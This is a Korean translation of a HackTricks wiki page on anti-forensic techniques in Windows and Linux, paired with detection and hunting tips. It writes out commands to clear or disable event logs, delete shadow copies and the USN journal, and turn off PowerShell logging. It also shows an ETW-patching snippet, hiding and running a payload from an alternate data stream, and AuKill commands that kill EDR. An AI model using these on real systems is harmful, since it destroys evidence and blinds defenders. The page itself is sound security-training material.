# <span class="translation-source-anchor" id="anti-forensic-techniques"></span>안티 포렌식 기법

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="timestamps"></span>타임스탬프

공격자는 탐지를 피하기 위해 **파일의 타임스탬프를 변경**하려 할 수 있습니다.\
MFT의 `$STANDARD_INFORMATION` \_\_ 및 \_\_ `$FILE_NAME` 속성에서 타임스탬프를 확인할 수 있습니다.

두 속성에는 각각 **수정**, **액세스**, **생성**, **MFT 레코드 수정** 타임스탬프가 4개 있습니다(MACE 또는 MACB).

**Windows 탐색기**와 다른 도구는 **`$STANDARD_INFORMATION`** 의 정보를 표시합니다.

### <span class="translation-source-anchor" id="timestomp---anti-forensic-tool"></span>TimeStomp - 안티 포렌식 도구

이 도구는 **수정**합니다. **`$STANDARD_INFORMATION`** 내부의 타임스탬프 정보를 **하지만** **수정하지 않습니다** . **`$FILE_NAME`** 내부의 정보는 따라서 **의심스러운** **활동을** **식별**할 수 있습니다.

### Usnjrnl

**USN 저널** (Update Sequence Number Journal)은 볼륨의 변경 사항을 추적하는 NTFS(Windows NT 파일 시스템)의 기능입니다. [**UsnJrnl2Csv**](https://github.com/jschicht/UsnJrnl2Csv) 도구를 사용하면 이러한 변경 사항을 조사할 수 있습니다.

![TimeStomp - 안티 포렌식 도구 - Usnjrnl: USN 저널(Update Sequence Number Journal)은 볼륨의 변경 사항을 추적하는 NTFS(Windows NT 파일 시스템)의 기능입니다. ...](<../../images/image (801).png>)

이전 이미지는 도구에서 표시한 **출력**으로, 파일에 일부 **변경이 수행되었음**을 **도구**에서 확인할 수 있습니다.

### $LogFile

**파일 시스템에 대한 모든 메타데이터 변경 사항은 기록됩니다** . [미리 쓰기 로깅](https://en.wikipedia.org/wiki/Write-ahead_logging)이라고 하는 프로세스를 통해 기록된 메타데이터는 NTFS 파일 시스템의 루트 디렉터리에 있는 `**$LogFile**`이라는 파일에 저장됩니다. [LogFileParser](https://github.com/jschicht/LogFileParser)와 같은 도구를 사용하면 이 파일을 분석하여 변경 사항을 식별할 수 있습니다.

![Usnjrnl - $LogFile: 파일 시스템의 모든 메타데이터 변경 사항은 미리 쓰기 로깅이라는 프로세스에 따라 기록됩니다. 기록된 메타데이터는 루트에 있는 $LogFile이라는 파일에 저장됩니다...](<../../images/image (137).png>)

다시 말해, 도구의 출력에서 **일부 변경이 수행되었음**을 확인할 수 있습니다.

같은 도구를 사용하면 **타임스탬프가 어떤 시각으로 변경되었는지** 식별할 수 있습니다:

![Usnjrnl - $LogFile: 같은 도구를 사용하면 타임스탬프가 어떤 시각으로 변경되었는지 식별할 수 있습니다](<../../images/image (1089).png>)

- CTIME: 파일 생성 시각
- ATIME: 파일 수정 시각
- MTIME: 파일 MFT 레지스트리 수정 시간
- RTIME: 파일 액세스 시간

### <span class="translation-source-anchor" id="standard_information-and-file_name-comparison"></span>`$STANDARD_INFORMATION` 및 `$FILE_NAME` 비교

수정이 의심스러운 파일을 식별하는 또 다른 방법은 두 속성의 시간을 비교하여 **불일치**를 찾는 것입니다.

### <span class="translation-source-anchor" id="nanoseconds"></span>나노초

**NTFS** 타임스탬프의 **정밀도**는 **100나노초**입니다. 따라서 2010-10-10 10:10:**00.000:0000처럼 표시된 타임스탬프가 있는 파일을 찾는 것은 매우 의심스럽습니다**.

### <span class="translation-source-anchor" id="setmace---anti-forensic-tool"></span>SetMace - 안티 포렌식 도구

이 도구는 `$STARNDAR_INFORMATION` 및 `$FILE_NAME` 속성을 모두 수정할 수 있습니다. 그러나 Windows Vista부터는 이 정보를 수정하려면 OS가 실행 중이어야 합니다.

## <span class="translation-source-anchor" id="data-hiding"></span>데이터 은닉

NFTS는 클러스터와 최소 정보 크기를 사용합니다. 즉, 파일이 클러스터 하나 반을 차지하면 파일이 삭제될 때까지 **남은 절반은 사용되지 않습니다** . 따라서 **이 슬랙 공간에 데이터를 숨길** 수 있습니다.

slacker와 같이 이 "숨겨진" 공간에 데이터를 숨길 수 있게 해주는 도구가 있습니다. 그러나 `$logfile` 및 `$usnjrnl`을 분석하면 데이터가 추가된 사실을 확인할 수 있습니다:

![SetMace - 안티 포렌식 도구 - 데이터 은닉: slacker와 같이 이 "숨겨진" 공간에 데이터를 숨길 수 있게 해주는 도구가 있습니다. 그러나 $logfile 및 $usnjrnl을 분석하면...](<../../images/image (1060).png>)

그런 다음 FTK Imager와 같은 도구를 사용해 슬랙 공간을 복구할 수 있습니다. 이러한 도구는 내용을 난독화하거나 암호화된 상태로 저장할 수도 있다는 점에 유의하세요.

## UsbKill

USB 포트의 변경 사항을 감지하면 **컴퓨터를 종료하는** 도구입니다.\
이를 알아내는 한 가지 방법은 실행 중인 프로세스를 살펴보고 **실행 중인 각 Python 스크립트를 검토하는** 것입니다.

## <span class="translation-source-anchor" id="live-linux-distributions"></span>라이브 Linux 배포판

이 배포판은 **RAM 메모리에서 실행됩니다** . 이를 탐지할 수 있는 유일한 방법은 **NTFS 파일 시스템이 쓰기 권한으로 마운트된 경우**입니다. 읽기 권한만으로 마운트된 경우에는 침입을 탐지할 수 없습니다.

## <span class="translation-source-anchor" id="secure-deletion"></span>안전한 삭제

[https://github.com/Claudio-C/awesome-data-sanitization](https://github.com/Claudio-C/awesome-data-sanitization)

### <span class="translation-source-anchor" id="delayed-windows-self-deletion"></span>Windows의 지연된 자기 삭제

실행 중인 Windows 이미지 파일은 해당 프로세스가 활성 상태인 동안 잠겨 있을 수 있습니다. 프로세스는 삭제 작업을 자식 `cmd.exe`에 넘기고, `choice`를 타이머로 사용한 뒤, 셸이 `del`에 도달하기 전에 종료할 수 있습니다. 이 지연을 통해 원래 프로세스가 이미지 핸들을 해제할 수 있습니다. 경로에 공백이 있으면 전체 경로를 따옴표로 묶어야 합니다.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

```cmd
cmd.exe /C choice /C Y /N /D Y /T 6 ^>nul ^& Del /F /Q "<full-path-of-current-executable>"
```

이 문자열을 다른 대화형 `cmd` 프롬프트에서 입력하지 않고 `cmd.exe`의 인수로 직접 전달하는 경우, `&` 대신 `^&`를 사용하고 `>nul` 대신 `^>nul`를 사용하세요. 이 작업은 디렉터리 항목을 제거합니다. **안전한 완전 삭제가 아니며** , 실행 흔적, 작업 흔적, 파일 시스템 저널 또는 기타 포렌식 흔적을 제거하지 않습니다. 명령줄에 `cmd.exe` 자식 프로세스가 잠깐 실행된 흔적이 있는지 살펴보세요. 명령줄에 `choice /T`, `Del`, 부모 프로세스의 이미지 경로가 함께 포함되어 있는지 확인하세요.<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="windows-configuration"></span>Windows 구성

Windows의 여러 로깅 방식을 비활성화하면 포렌식 조사가 훨씬 어려워질 수 있습니다.

### <span class="translation-source-anchor" id="disable-timestamps---userassist"></span>타임스탬프 비활성화 - UserAssist

이 레지스트리 키에는 사용자가 각 실행 파일을 실행한 날짜와 시간이 기록됩니다.

UserAssist를 비활성화하려면 다음 두 단계를 따르세요.

1. 두 레지스트리 키 `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackProgs` 및 `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Advanced\Start_TrackEnabled`를 모두 0으로 설정해 UserAssist를 비활성화하도록 지정합니다.
2. `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\<hash>`처럼 생긴 레지스트리 하위 트리를 삭제합니다.

### <span class="translation-source-anchor" id="disable-timestamps---prefetch"></span>타임스탬프 비활성화 - Prefetch

이 기능은 Windows 시스템의 성능 향상을 위해 실행된 애플리케이션 정보를 저장합니다. 그러나 포렌식 작업에도 유용할 수 있습니다.

- `regedit`를 실행합니다.
- 파일 경로 `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SessionManager\Memory Management\PrefetchParameters`를 선택합니다.
- `EnablePrefetcher`와 `EnableSuperfetch`를 모두 마우스 오른쪽 버튼으로 클릭합니다.
- 각 항목에서 수정을 선택해 값을 1(또는 3)에서 0으로 변경합니다.
- 다시 시작합니다.

### <span class="translation-source-anchor" id="disable-timestamps---last-access-time"></span>타임스탬프 비활성화 - 마지막 액세스 시간

Windows NT 서버에서 NTFS 볼륨의 폴더를 열 때마다 시스템은 **나열된 각 폴더의 타임스탬프 필드를 업데이트**하는데, 이를 마지막 액세스 시간이라고 합니다. 사용량이 많은 NTFS 볼륨에서는 이로 인해 성능이 저하될 수 있습니다.

1. 레지스트리 편집기(Regedit.exe)를 엽니다.
2. `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\FileSystem`로 이동합니다.
3. `NtfsDisableLastAccessUpdate`를 찾습니다. 없다면 이 DWORD를 추가하고 값을 1로 설정해 해당 프로세스를 비활성화합니다.
4. 레지스트리 편집기를 닫고 서버를 다시 시작합니다.

### <span class="translation-source-anchor" id="delete-usb-history"></span>USB 기록 삭제

모든 **USB 장치 항목**은 Windows 레지스트리의 **USBSTOR** 레지스트리 키에 저장됩니다. 이 키에는 PC나 노트북에 USB 장치를 연결할 때마다 생성되는 하위 키가 포함됩니다. 이 키는 H`KEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Enum\USBSTOR`에서 찾을 수 있습니다. **이 항목을 삭제하면** USB 기록이 삭제됩니다.\
삭제했는지 확인하고(또는 삭제하는 데) [**USBDeview**](https://www.nirsoft.net/utils/usb_devices_view.html) 도구를 사용할 수도 있습니다.

USB에 관한 정보를 저장하는 또 다른 파일은 `C:\Windows\INF` 안에 있는 `setupapi.dev.log` 파일입니다. 이 파일도 삭제해야 합니다.

### <span class="translation-source-anchor" id="disable-shadow-copies"></span>섀도 복사본 비활성화

**나열** : `vssadmin list shadowstorage`\
**삭제** : `vssadmin delete shadow`를 실행합니다.

[https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html](https://www.ubackup.com/windows-10/how-to-delete-shadow-copies-windows-10-5740.html)에서 제안하는 단계를 따라 GUI를 통해 삭제할 수도 있습니다.

섀도 복사본을 비활성화하려면 [여기의 단계](https://support.waters.com/KB_Inf/Other/WKB15560_How_to_disable_Volume_Shadow_Copy_Service_VSS_in_Windows)를 따르세요:

1. Windows 시작 버튼을 클릭한 다음 텍스트 검색창에 "services"를 입력해 서비스 프로그램을 엽니다.
2. 목록에서 "Volume Shadow Copy"를 찾아 선택한 다음, 마우스 오른쪽 버튼을 클릭해 속성을 엽니다.
3. "Startup type" 드롭다운 메뉴에서 사용 안 함을 선택한 다음 적용과 확인을 클릭해 변경 사항을 확정합니다.

레지스트리에서 섀도 복사본에 복사할 파일의 구성도 수정할 수 있습니다`HKLM\SYSTEM\CurrentControlSet\Control\BackupRestore\FilesNotToSnapshot`

### <span class="translation-source-anchor" id="overwrite-deleted-files"></span>삭제된 파일 덮어쓰기

- **Windows 도구**인 `cipher /w:C`를 사용할 수 있습니다. 이 명령은 C 드라이브의 사용 가능한 미할당 디스크 공간에서 모든 데이터를 제거하도록 cipher에 지시합니다.
- [**Eraser**](https://eraser.heidi.ie)와 같은 도구를 사용할 수도 있습니다.

### <span class="translation-source-anchor" id="delete-windows-event-logs"></span>Windows 이벤트 로그 삭제

- Windows + R --> eventvwr.msc --> "Windows Logs"를 확장 --> 각 범주를 마우스 오른쪽 버튼으로 클릭하고 "Clear Log" 선택
- `for /F "tokens=*" %1 in ('wevtutil.exe el') DO wevtutil.exe cl "%1"`
- `Get-EventLog -LogName * | ForEach { Clear-EventLog $_.Log }`

### <span class="translation-source-anchor" id="disable-windows-event-logs"></span>Windows 이벤트 로그 비활성화

- `reg add 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\eventlog' /v Start /t REG_DWORD /d 4 /f`
- 서비스 섹션에서 "Windows Event Log" 서비스를 비활성화합니다.
- `WEvtUtil.exec clear-log` 또는 `WEvtUtil.exe cl`

### <span class="translation-source-anchor" id="disable-usnjrnl"></span>$UsnJrnl 비활성화

- `fsutil usn deletejournal /d c:`

---

## <span class="translation-source-anchor" id="advanced-logging--trace-tampering-2023-2025"></span>고급 로깅 및 추적 변조(2023~2025)

### <span class="translation-source-anchor" id="powershell-scriptblockmodule-logging"></span>PowerShell ScriptBlock/Module 로깅

최신 Windows 10/11 및 Windows Server 버전은 
`Microsoft-Windows-PowerShell/Operational`(이벤트 4104/4105/4106)에 **풍부한 PowerShell 포렌식 아티팩트**를 보관합니다.  
공격자는 이를 실시간으로 비활성화하거나 삭제할 수 있습니다:

```powershell
# Turn OFF ScriptBlock & Module logging (registry persistence)
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Microsoft\\PowerShell\\3\\PowerShellEngine" \
                 -Name EnableScriptBlockLogging -Value 0 -PropertyType DWord -Force
New-ItemProperty -Path "HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" \
                 -Name EnableModuleLogging -Value 0 -PropertyType DWord -Force

# In-memory wipe of recent PowerShell logs
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' |
  Remove-WinEvent               # requires admin & Win11 23H2+
```

방어 담당자는 해당 레지스트리 키의 변경과 대량의 PowerShell 이벤트 삭제를 모니터링해야 합니다.

### <span class="translation-source-anchor" id="etw-event-tracing-for-windows-patch"></span>ETW(Event Tracing for Windows) 패치

엔드포인트 보안 제품은 ETW에 크게 의존합니다. 2024년에 널리 사용된 우회 방법 중 하나는 메모리에서 `ntdll!EtwEventWrite`/`EtwEventWriteFull`을
패치해 모든 ETW 호출이 이벤트를 발생시키지 않고 `STATUS_SUCCESS`를 반환하도록 하는 것입니다:<sup>[[5]](#references)</sup>

```c
// 0xC3 = RET on x64
unsigned char patch[1] = { 0xC3 };
WriteProcessMemory(GetCurrentProcess(),
                   GetProcAddress(GetModuleHandleA("ntdll.dll"), "EtwEventWrite"),
                   patch, sizeof(patch), NULL);
```

공개 PoC(예: `EtwTiSwallow`)는 PowerShell이나 C++로 동일한 프리미티브를 구현합니다.  
패치가 **프로세스 내부에만 적용**되므로, 다른 프로세스에서 실행 중인 EDR은 이를 놓칠 수 있습니다.<sup>[[5]](#references)</sup>
탐지: 메모리의 `ntdll`과 디스크의 파일을 비교하거나, 사용자 모드에 진입하기 전에 후킹합니다.

### <span class="translation-source-anchor" id="alternate-data-streams-ads-revival"></span>대체 데이터 스트림(ADS)의 부활

2023년 악성코드 캠페인(예: **FIN12** 로더)에서 기존 스캐너의 눈을 피하기 위해 2단계 바이너리를 ADS
내부에 저장하는 사례가 관찰되었습니다:

```cmd
rem Hide cobalt.bin inside an ADS of a PDF
type cobalt.bin > report.pdf:win32res.dll
rem Execute directly
wmic process call create "cmd /c report.pdf:win32res.dll"
```

`dir /R`, `Get-Item -Stream *` 또는 Sysinternals의 `streams64.exe`로 스트림을 열거합니다.
호스트 파일을 FAT/exFAT으로 복사하거나 SMB를 통해 복사하면 숨겨진 스트림이 제거되며, 조사관은 이를 이용해
페이로드를 복구할 수 있습니다.

### <span class="translation-source-anchor" id="byovd--aukill-2023"></span>BYOVD와 “AuKill”(2023)

취약한 드라이버를 직접 가져와 사용하는 방식(Bring-Your-Own-Vulnerable-Driver)은 랜섬웨어
침입에서 **포렌식 방해**에 일상적으로 활용되고 있습니다.  
오픈 소스 도구 **AuKill**은 서명되었지만 취약한 드라이버(`procexp152.sys`)를 로드해
암호화 및 로그 삭제 **이전에** EDR과 포렌식 센서를 일시 중단하거나 종료합니다:<sup>[[1]](#references)</sup>

```cmd
AuKill.exe -e "C:\\Program Files\\Windows Defender\\MsMpEng.exe"
AuKill.exe -k CrowdStrike
```

이후 드라이버가 제거되어 흔적이 거의 남지 않습니다.<sup>[[1]](#references)</sup>  
완화책: Microsoft 취약 드라이버 차단 목록(HVCI/SAC)을 활성화하고,
사용자 쓰기 가능 경로에서 커널 서비스가 생성되면 경고를 설정합니다.

---

## <span class="translation-source-anchor" id="linux-anti-forensics-self-patching-and-cloud-c2-20232025"></span>Linux 안티포렌식: 자체 패치와 클라우드 C2(2023–2025)

### <span class="translation-source-anchor" id="selfpatching-compromised-services-to-reduce-detection-linux"></span>탐지를 줄이기 위한 침해된 서비스의 자체 패치(Linux)
공격자는 재침해를 방지하는 동시에 취약점 기반 탐지를 억제하기 위해 서비스를 익스플로잇한 직후 해당 서비스를 점점 더 자주 ‘자체 패치’합니다. 취약한 구성 요소를 최신 정식 업스트림 바이너리/JAR로 교체해 스캐너에는 호스트가 패치된 것으로 표시되게 하면서, 지속성과 C2는 유지하는 방식입니다.<sup>[[3]](#references)</sup>

예시: Apache ActiveMQ OpenWire 원격 코드 실행(RCE)(CVE‑2023‑46604).<sup>[[3]](#references)[[4]](#references)</sup>
- 익스플로잇 이후 공격자는 Maven Central(repo1.maven.org)에서 정식 JAR을 가져와 ActiveMQ 설치 디렉터리의 취약한 JAR을 삭제한 다음 브로커를 재시작했습니다.
- 이로써 최초의 RCE 취약점은 차단했지만, 다른 침투 경로(cron, SSH 설정 변경, 별도의 C2 임플란트)는 유지했습니다.

작전 사례(설명용)
```bash
# ActiveMQ install root (adjust as needed)
AMQ_DIR=/opt/activemq
cd "$AMQ_DIR"/lib

# Fetch patched JARs from Maven Central (versions as appropriate)
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-client/5.18.3/activemq-client-5.18.3.jar
curl -fsSL -O https://repo1.maven.org/maven2/org/apache/activemq/activemq-openwire-legacy/5.18.3/activemq-openwire-legacy-5.18.3.jar

# Remove vulnerable files and ensure the service uses the patched ones
rm -f activemq-client-5.18.2.jar activemq-openwire-legacy-5.18.2.jar || true
ln -sf activemq-client-5.18.3.jar activemq-client.jar
ln -sf activemq-openwire-legacy-5.18.3.jar activemq-openwire-legacy.jar

# Apply changes without removing persistence
systemctl restart activemq || service activemq restart
```

포렌식/헌팅 팁
- 예정에 없던 바이너리/JAR 교체가 있었는지 서비스 디렉터리를 검토합니다:
  - Debian/Ubuntu: `dpkg -V activemq`를 실행하고 파일 해시/경로를 저장소 미러와 비교합니다.
  - RHEL/CentOS: `rpm -Va 'activemq*'`
  - 디스크에 있지만 패키지 관리자가 소유하지 않는 JAR 버전이나, 별도 경로를 통해 갱신된 심볼릭 링크가 있는지 확인합니다.
- 타임라인: `find "$AMQ_DIR" -type f -printf '%TY-%Tm-%Td %TH:%TM %p\n' | sort` 침해가 발생한 시간대와 ctime/mtime을 대조합니다.
- 셸 기록/프로세스 텔레메트리: 최초 익스플로잇 직후 `repo1.maven.org` 또는 다른 아티팩트 CDN에서 `curl`/`wget`을 사용한 흔적을 확인합니다.
- 변경 관리: 패치된 버전이 있는지만 확인하지 말고, 누가 왜 “패치”를 적용했는지 검증하세요.

### <span class="translation-source-anchor" id="cloudservice-c2-with-bearer-tokens-and-antianalysis-stagers"></span>Bearer 토큰 및 분석 방지 스테이저를 이용한 클라우드 서비스 C2
관찰된 공격 기법에는 여러 장거리 C2 경로와 분석 방지 패키징이 결합되어 있었습니다.<sup>[[3]](#references)</sup>
- 샌드박싱과 정적 분석을 방해하기 위한 비밀번호 보호 PyInstaller ELF 로더(예: 암호화된 PYZ, `/_MEI*` 아래의 임시 추출).
  - 지표: `strings`에서 `PyInstaller`, `pyi-archive`, `PYZ-00.pyz`, `MEIPASS` 등의 문자열이 발견됩니다.
  - 런타임 아티팩트: `/tmp/_MEI*` 또는 사용자 지정 `--runtime-tmpdir` 경로로 추출됩니다.
- 하드코딩된 OAuth Bearer 토큰을 사용하는 Dropbox 기반 C2
  - 네트워크 지표: `api.dropboxapi.com` / `content.dropboxapi.com` 및 `Authorization: Bearer <token>`.
  - 프록시/NetFlow/Zeek/Suricata에서 평소 파일을 동기화하지 않는 서버 워크로드가 Dropbox 도메인으로 아웃바운드 HTTPS 연결을 하는지 추적하세요.
- 터널링(예: Cloudflare Tunnel `cloudflared`)을 통한 병렬/백업 C2로 한 채널이 차단되어도 제어를 유지합니다.
  - 호스트 IOC: `cloudflared` 프로세스/유닛, `~/.cloudflared/*.json`의 구성 파일, Cloudflare 엣지로 나가는 443 포트 연결.

### <span class="translation-source-anchor" id="persistence-and-hardening-rollback-to-maintain-access-linux-examples"></span>접근 유지를 위한 지속성 및 “보안 설정 되돌리기”(Linux 예시)
공격자는 지속적인 접근 경로와 자체 패치를 함께 사용하는 경우가 많습니다.<sup>[[3]](#references)</sup>
- Cron/Anacron: 주기적으로 실행되도록 각 `/etc/cron.*/` 디렉터리의 `0anacron` 스텁을 수정합니다.
  - Hunt:
    ```bash
    for d in /etc/cron.*; do [ -f "$d/0anacron" ] && stat -c '%n %y %s' "$d/0anacron"; done
    grep -R --line-number -E 'curl|wget|python|/bin/sh' /etc/cron.*/* 2>/dev/null
    ```
- SSH 구성의 보안 강화 설정 되돌리기: root 로그인을 활성화하고 권한이 낮은 계정의 기본 셸을 변경합니다.
  - root 로그인 활성화를 추적하세요:
    ```bash
    grep -E '^\s*PermitRootLogin' /etc/ssh/sshd_config
    # flag values like "yes" or overly permissive settings
    ```
  - 시스템 계정(예: `games`)에 의심스러운 대화형 셸이 설정되어 있는지 추적하세요:
    ```bash
    awk -F: '($7 ~ /bin\/(sh|bash|zsh)/ && $1 ~ /^(games|lp|sync|shutdown|halt|mail|operator)$/) {print}' /etc/passwd
    ```
- 무작위로 생성된 짧은 이름(영문자 8개)의 비콘 아티팩트가 디스크에 생성되며 클라우드 C2와도 통신합니다:
  - Hunt:
    ```bash
    find / -maxdepth 3 -type f -regextype posix-extended -regex '.*/[A-Za-z]{8}$' \
      -exec stat -c '%n %s %y' {} \; 2>/dev/null | sort
    ```

방어자는 이러한 아티팩트를 외부 노출 및 서비스 패치 이벤트와 연관 지어, 최초 침해를 숨기기 위해 사용된 포렌식 방해 목적의 자체 복구를 찾아내야 합니다.

## <span class="translation-source-anchor" id="static-embedded-shell-execution"></span>정적으로 임베드된 셸 실행

인터프리터와 명령어 구현이 내장된 스크립트 래퍼는 `/bin/sh`와 별도의 유틸리티 프로세스를 실행하는 대신, 하나의 실행 파일 안에서 지원되는 셸 작업을 수행할 수 있습니다. HimitsuShell은 이러한 정적 musl 바이너리를 빌드합니다. [SHc 래퍼](../../linux-hardening/processes-crontab-systemd-dbus/cron-and-systemd-timers.md)와 달리, 내장 명령을 실행하는 데 호스트 셸이나 별도의 유틸리티 프로세스를 시작할 필요가 없습니다. 지원되지 않는 명령은 시스템 셸로 대체 실행될 수 있습니다.<sup>[[9]](#references)</sup>

이로 인해 셸 프로세스 및 자식 `execve`의 가시성이 낮아집니다.<sup>[[9]](#references)</sup> 래퍼 프로세스와 시스템 호출은 커널 추적점으로 계속 관찰할 수 있으므로, 커널 추적으로도 보이지 않는다는 프로젝트의 주장을 문자 그대로 받아들여서는 안 됩니다.<sup>[[9]](#references)[[11]](#references)</sup>

문서화된 x86_64 빌드의 경우 입력 파일 이름을 `launcher.sh`로 유지하고 컴파일 전에 컨테이너에 복사하세요. 출력 파일은 `safeLauncher`입니다:<sup>[[9]](#references)</sup>

```bash
curl -LO https://github.com/HimitsuShell/Himitsu/releases/download/v2.1.0/himitsu_core_x86_64_linux_musl.tar.gz
docker load -i himitsu_core_x86_64_linux_musl.tar.gz
docker run --name himitsu_core -d -it himitsu_core
docker cp launcher.sh himitsu_core:/var/work/
docker exec himitsu_core /var/work/compile.sh
docker cp himitsu_core:/var/work/safeLauncher .
```

공개된 `compile.sh`는 스크립트를 AES-256-CTR로 암호화하고, 만료 값과 중간 키/IV를 AES-256-CBC로 암호화하며, 암호화된 파일을 `xxd -i`로 C 배열로 변환한 다음 `lib.bc`와 `-static -s` 옵션을 사용해 링크합니다. 최종 암호화 키와 IV도 함께 삽입되므로, 이는 손쉬운 정적 추출을 막기 위한 것이지 절대로 복구할 수 없는 비밀은 아닙니다.<sup>[[10]](#references)</sup>

기본 LLVM 패스는 `-sobf`와 `-sub`입니다. 빌드하기 전에 `/var/work/compile.sh`를 편집하면 제어 흐름 평탄화(`fla`)나 가짜 제어 흐름(`bcf`)처럼 문서화된 대안을 활성화할 수 있습니다.<sup>[[9]](#references)[[10]](#references)</sup>

이 래퍼에 의존하기 전에 스크립트 호환성을 테스트하세요. 프로젝트는 POSIX 셸 구문을 대상으로 하며 Bash/Zsh 스크립트는 실패할 수 있다고 경고하고, 내장 명령어 집합에 없는 명령은 시스템 셸을 호출한다고 설명합니다.<sup>[[9]](#references)</sup>

평탄화된 제어 흐름 분석은 [제한된 실행 슬라이스로 평탄화된 제어 흐름 우회하기](../../reversing/reversing-tools-basic-methods/#bypass-flattened-control-flow-with-a-narrow-execution-slice)를 참조하세요.

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Sophos X-Ops – AuKill: EDR을 비활성화하는 무기화된 취약 드라이버 (2023년 3월)](https://news.sophos.com/en-us/2023/03/07/aukill-a-weaponized-vulnerable-driver-for-disabling-edr)
- [2] [Red Canary – 은밀성을 위한 EtwEventWrite 패치: 탐지 및 헌팅 (2024년 6월)](https://redcanary.com/blog/etw-patching-detection)
- [3] [Red Canary – 지속성을 위한 패치: DripDropper Linux 악성코드의 클라우드 내 이동 방식](https://redcanary.com/blog/threat-intelligence/dripdropper-linux-malware/)
- [4] [CVE‑2023‑46604 – Apache ActiveMQ OpenWire 원격 코드 실행 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)
- [5] [.NET 숨기기 - ETW (Adam Chester / XPN)](https://blog.xpnsec.com/hiding-your-dotnet-etw/)
- [6] [FortiGuard Labs – 정식 소프트웨어에 내장된 SectopRAT 변종의 발견](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [7] [Microsoft Learn – choice 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/choice)
- [8] [Microsoft Learn – del 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/del)
- [9] [HimitsuShell README](https://github.com/HimitsuShell/HimitsuShell)
- [10] [HimitsuShell 빌드 스크립트](https://github.com/HimitsuShell/HimitsuShell/blob/main/inside_container/compile.sh)
- [11] [Linux 커널 이벤트 히스토그램 및 시스템 호출 추적](https://docs.kernel.org/trace/histogram.html)
